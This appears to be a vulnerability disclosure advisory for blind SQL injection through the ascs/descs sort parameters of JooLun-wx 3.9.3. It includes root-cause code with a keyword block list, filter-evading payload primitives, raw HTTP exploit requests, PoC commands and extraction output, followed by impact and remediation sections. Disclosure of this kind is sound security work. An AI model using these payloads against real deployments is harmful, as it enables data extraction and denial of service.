# JooLun-wx 3.9.3: SQL injection in `ORDER BY` through the sort parameters `ascs` / `descs`

| | |
|---|---|
| Vendor | JooLun — <https://www.joolun.com> |
| Product | JooLun-wx, open-source WeChat mini-program mall (Spring Boot 4.1.2, MyBatis-Plus 3.5.18.1, MySQL) |
| Sources | <https://github.com/Joolun/JooLun-wx> · <https://gitee.com/joolun/JooLun-wx> |
| Affected version | 3.9.3 (verified by test); tags 3.9.1 and 3.9.2 contain the same vulnerable class |
| Commit | [`8ebfb4add42b9df592774a889dc7b635f001a410`](https://github.com/Joolun/JooLun-wx/commit/8ebfb4add42b9df592774a889dc7b635f001a410) (2026-11-03) |
| Class | CWE-89, SQL Injection |
| Authentication | Required: a back-office user holding the permission `mall:goodsspu:index`, or any logged-in mini-program member |
| PoC | [`poc.py`](poc.py) — Python 3, standard library only |

## Summary

Every paginated endpoint of JooLun-wx accepts the request parameters `ascs` and `descs` as sort
fields. A global argument resolver, `SqlFilterArgumentResolver`, copies these values into the
MyBatis-Plus `Page` object after checking them against a black list of 12 keywords. MyBatis-Plus
then appends the value verbatim to the SQL statement as `ORDER BY <value> ASC|DESC`. Any SQL
expression that does not contain one of the 12 keywords is evaluated by MySQL.

An authenticated user - any registered mall member is enough - can therefore execute arbitrary
expressions in `ORDER BY`: read data through a boolean side channel (the row order changes with
the condition), force heavy computations with `benchmark()` (each sorted row evaluates the
expression once), or keep database connections busy for an arbitrary time.

## Root cause

The resolver is registered for every controller method that declares a MyBatis-Plus `Page`
argument ([`WebMvcConfig.java#L20-L23`](https://github.com/Joolun/JooLun-wx/blob/8ebfb4add42b9df592774a889dc7b635f001a410/joolun-wx/joolun-admin/src/main/java/com/joolun/web/core/config/WebMvcConfig.java#L20-L23)).
Its only validation is a case-insensitive substring match against a keyword list
([`SqlFilterArgumentResolver.java#L60-L61`](https://github.com/Joolun/JooLun-wx/blob/8ebfb4add42b9df592774a889dc7b635f001a410/joolun-wx/joolun-admin/src/main/java/com/joolun/web/core/resolver/SqlFilterArgumentResolver.java#L60-L61),
[`#L81-L84`](https://github.com/Joolun/JooLun-wx/blob/8ebfb4add42b9df592774a889dc7b635f001a410/joolun-wx/joolun-admin/src/main/java/com/joolun/web/core/resolver/SqlFilterArgumentResolver.java#L81-L84),
[`#L93-L95`](https://github.com/Joolun/JooLun-wx/blob/8ebfb4add42b9df592774a889dc7b635f001a410/joolun-wx/joolun-admin/src/main/java/com/joolun/web/core/resolver/SqlFilterArgumentResolver.java#L93-L95)):

```java
private final static String[] KEYWORDS = { "master", "truncate", "insert", "select", "delete", "update", "declare",
        "alter", "drop", "sleep", "extractvalue", "concat" };

String[] ascs  = request.getParameterValues("ascs");
String[] descs = request.getParameterValues("descs");

Arrays.stream(s).filter(sqlInjectPredicate()).map(OrderItem::asc).collect(Collectors.toList())

private Predicate<String> sqlInjectPredicate() {
    return sql -> Arrays.stream(KEYWORDS).noneMatch(keyword -> StrUtil.containsIgnoreCase(sql, keyword));
}
```

There is no white list of sortable columns, no escaping and no syntax validation. The
`PaginationInnerInterceptor` ([`MybatisPlusConfig.java#L24`](https://github.com/Joolun/JooLun-wx/blob/8ebfb4add42b9df592774a889dc7b635f001a410/joolun-wx/joolun-framework/src/main/java/com/joolun/framework/config/MybatisPlusConfig.java#L24))
takes `OrderItem.column` as is. The statements used by the list pages have no `ORDER BY` of their
own (e.g. [`GoodsSpuMapper.xml#L146-L164`](https://github.com/Joolun/JooLun-wx/blob/8ebfb4add42b9df592774a889dc7b635f001a410/joolun-wx/joolun-mall/src/main/resources/mapper/mall/GoodsSpuMapper.xml#L146-L164)),
so the injected one is always effective.

## Affected endpoints

The resolver is global. 24 controller methods declare a `Page` argument (18 back-office, 6
mini-program); all of them accept the two parameters.

Verified on 3.9.3 with a time-based payload:

- Back office (`Authorization: Bearer <token>`):
  `/goodsspu/page`, `/goodscategory/page`, `/malluser/page`, `/shoppingcart/page`,
  `/useraddress/page`, `/wxmsg/page`
- Mini-program API (`third-session: <member session>`): `/weixin/api/ma/goodsspu/page`

Found by code review, not tested:

- Back office: `/coupon/page`, `/freepublish/page`, `/freighttemplat/page`, `/goodsreview/page`,
  `/orderinfo/page`, `/orderitem/afterSalePage`, `/orderlogistics/page`, `/wxautoreply/page`,
  `/wxdraft/page`, `/wxmaterial/page`, `/wxuser/page`,
  `/wxma/operations/shipping/orders`
- Mini-program API: `/weixin/api/ma/goodsreview/page`, `/weixin/api/ma/member/points`,
  `/weixin/api/ma/orderinfo/page`, `/weixin/api/ma/shoppingcart/page`,
  `/weixin/api/ma/useraddress/page`

Authentication differs between the two groups:

- Back-office endpoints such as
  [`GoodsSpuController#getGoodsSpuPage`](https://github.com/Joolun/JooLun-wx/blob/8ebfb4add42b9df592774a889dc7b635f001a410/joolun-wx/joolun-admin/src/main/java/com/joolun/web/controller/mall/GoodsSpuController.java#L43-L47)
  require the matching `@PreAuthorize` permission (`mall:goodsspu:index` for the goods list).
- The mini-program endpoints are permitted by Spring Security (`/weixin/api/**`). The only check
  is [`ThirdSessionInterceptor`](https://github.com/Joolun/JooLun-wx/blob/8ebfb4add42b9df592774a889dc7b635f001a410/joolun-wx/joolun-weixin/src/main/java/com/joolun/weixin/interceptor/ThirdSessionInterceptor.java#L43-L62),
  which verifies that the `third-session` header refers to an existing session. Every member who
  logged into the mini-program holds such a session;
  [`GoodsSpuApi#getGoodsSpuPage`](https://github.com/Joolun/JooLun-wx/blob/8ebfb4add42b9df592774a889dc7b635f001a410/joolun-wx/joolun-admin/src/main/java/com/joolun/web/api/GoodsSpuApi.java#L31-L46)
  itself performs no further authorization.

The mini-program endpoint was tested on a local instance with a member session placed in Redis,
because a real WeChat login is not possible in a lab. The interceptor only checks that the
session exists.

## Exploitation notes

MyBatis-Plus 3.5.18.1 removes the characters `' " < > & * + = # - ;` and white space from
`OrderItem.column`
([`OrderItem.setColumn`](https://github.com/baomidou/mybatis-plus/blob/v3.5.18.1/mybatis-plus-core/src/main/java/com/baomidou/mybatisplus/core/metadata/OrderItem.java)
calls
[`StringUtils.replaceAllBlank`](https://github.com/baomidou/mybatis-plus/blob/v3.5.18.1/mybatis-plus-core/src/main/java/com/baomidou/mybatisplus/core/toolkit/StringUtils.java)).
This is not a security control and it is easy to circumvent, but it has two consequences:

- The obvious payload `if(ascii(substr(database(),1,1))>100,id,name)` fails: MySQL receives
  `ORDER BY if(ascii(substr(database(),1,1))100,id,name) ASC` and reports a syntax error.
- `'`, `"`, white space and comparison operators are unavailable. Parentheses, commas, `|`, `^`,
  `/`, `%`, `!`, `@`, `$`, `:`, `_`, `?`, `.` and backticks pass through.

Because `select` is one of the black-listed keywords, sub-queries are not possible. Working
primitives are:

| Purpose | Payload fragment |
|---|---|
| Equality | `ascii(substr(database(),1,1)) in(106)` |
| Comparison for a binary search (`x <= n`) | `least(x,n) in(x)` |
| Time-based delay | `benchmark(3000000,sha1(1))` (`sleep` is black-listed, `benchmark` is not) |
| Boolean wrapper | `if(<condition>,id,name)` |

In the URL the payload must be percent-encoded (`>` sent literally is rejected by Tomcat with
HTTP 400).

## Running the PoC

```
# back office, the captcha (an arithmetic expression) is saved as captcha.jpg and entered manually
python3 poc.py --url http://127.0.0.1:7500 --username admin --password <password>

# back office with an existing JWT
python3 poc.py --url http://127.0.0.1:7500 --token <token>

# mini-program member endpoint
python3 poc.py --url http://127.0.0.1:7500 --third-session <third-session>
```

The PoC only reads `database()` and `version()` through the blind channel, exits with code 0
when the injection is confirmed and prints every payload it sends. A complete run is saved in
[`sample-output.txt`](sample-output.txt):

```
[1] Baseline request: 2 record(s), id order: 2042590870771064833, 2043983789071441922
[2] ascs=select -> code 200, no SQL error: the keyword is dropped by the black list of SqlFilterArgumentResolver
[3] ascs=if(ascii(substr(database(),1,1))>100,id,name) -> code 500, SQL syntax error
    The ">" never reaches MySQL. MyBatis-Plus 3.5.18.1 removes ' " < > & * + = # - ; and white space
    from the sort column, so MySQL receives "ORDER BY if(ascii(substr(database(),1,1))100,id,name) ASC".
    Database error: ... near '100,id,name) ASC LIMIT 10'
[4] Boolean oracle: ascs=if(1,id,name) -> 2042590870771064833, 2043983789071441922
                    ascs=if(0,id,name) -> 2043983789071441922, 2042590870771064833
    Two different row orders: MySQL evaluates the injected expression in ORDER BY.
[5] Blind extraction, binary search on "least(ascii(substr(<expr>,pos,1)),n) in(ascii(substr(<expr>,pos,1)))":
    database() = 'joolun_ry'
    version()  = '8.0.32'  (122 requests)
[6] Time-based check with ascs=if(<cond>,benchmark(3000000,sha1(1)),id): cond 0 -> 0.04 s | cond 1 -> 2.27 s
    The benchmark runs once per sorted row; "sleep" is black-listed, "benchmark" is not.

[+] Result: VULNERABLE - http://127.0.0.1:7500/goodsspu/page
    - boolean oracle: two different row orders for a true and a false condition
    - blind extraction: database()='joolun_ry', version()='8.0.32'
    - time-based delay: 2.27 s for a true condition vs 0.04 s for a false one
    Total requests: 129
```

## Raw HTTP requests

Replace `<token>` with the JWT returned by `POST /login`.

```http
GET /goodsspu/page?current=1&size=10&ascs=if(1,id,name) HTTP/1.1
Host: 127.0.0.1:7500
Authorization: Bearer <token>
Connection: close
```

Response (trimmed): `{"code":200,"data":{"records":[{"id":"2042590870771064833",...},{"id":"2043983789071441922",...}]}}`

```http
GET /goodsspu/page?current=1&size=10&ascs=if(0,id,name) HTTP/1.1
Host: 127.0.0.1:7500
Authorization: Bearer <token>
Connection: close
```

Response (trimmed): the same two records in the opposite order. The condition is evaluated by
MySQL.

```http
GET /goodsspu/page?current=1&size=10&ascs=if(ascii(substr(database(),1,1))in(106),id,name) HTTP/1.1
Host: 127.0.0.1:7500
Authorization: Bearer <token>
Connection: close
```

Response (trimmed): id order (true: the first character of `database()` is `j`). With `in(107)`
the response shows the name order (false).

```http
GET /goodsspu/page?current=1&size=10&ascs=if(1,benchmark(3000000,sha1(1)),id) HTTP/1.1
Host: 127.0.0.1:7500
Authorization: Bearer <token>
Connection: close
```

Response: about 2 s instead of 0.04 s with `if(0,...)`.

Mini-program member endpoint (no back-office token needed):

```http
GET /weixin/api/ma/goodsspu/page?current=1&size=10&ascs=if(0,id,name) HTTP/1.1
Host: 127.0.0.1:7500
third-session: <member session>
Connection: close
```

## Impact

- **Confidentiality (low).** Blind inference of database functions such as `database()`,
  `version()`, `user()` and of column values of the table being paged. Sub-queries are blocked by
  the keyword list, so other tables cannot be read directly.
- **Integrity (none).** `ORDER BY` cannot modify data and stacked queries are not possible.
- **Availability (high).** `benchmark()` runs once per sorted row for every request and its
  iteration count is not limited. On `/malluser/page` (20 rows) a single request with
  `benchmark(3000000,sha1(1))` kept the query running for 15.5 s; larger values tie up database
  connections and CPU for as long as the attacker wants. Any registered mall member can do this.

## Remediation

1. Replace the keyword list by a strict white list. Accept a sort field only if it matches
   `^[A-Za-z0-9_]+$` **and** is one of the columns of the entity that the endpoint pages (or of
   a per-endpoint list of sortable columns). Reject or drop everything else.
2. Do not rely on the character removal of MyBatis-Plus and do not use a regular expression alone:
   the pattern of RuoYi's `SqlUtil.escapeOrderBySql` (`[a-zA-Z0-9_\ \,\.]+`) still allows boolean
   blind injection with `CASE WHEN ... LIKE ...` ([RuoYi issue #310](https://github.com/yangzongzhuan/RuoYi/issues/310)).
3. For the mini-program pages, sort by a fixed column chosen by the server.
4. Reference: pig fixed the same pattern in 4.1.1 by validating sort columns against a white list
   ([commit 9b63111](https://github.com/pig-mesh/pig/commit/9b6311161e346d7626c81d993044072fed2dca07)).

## Disclosure

- 2026-12-21: Vendor notified with a public issue report: <https://github.com/Joolun/JooLun-wx/issues/10>
- Submitted to VulDB (Submit #1133586) with a request for a CVE assignment.

## References

- Vendor: <https://www.joolun.com>
- Sources: <https://github.com/Joolun/JooLun-wx> · <https://gitee.com/joolun/JooLun-wx>
- Vulnerable commit: `8ebfb4add42b9df592774a889dc7b635f001a410`
- MyBatis-Plus character removal: <https://github.com/baomidou/mybatis-plus/blob/v3.5.18.1/mybatis-plus-core/src/main/java/com/baomidou/mybatisplus/core/metadata/OrderItem.java>
- Same pattern in another product: [CVE-2026-115997](https://www.cve.org/CVERecord?id=CVE-2026-115997)
  (pig-mesh pig; a different vendor and code base, not affected by this report)
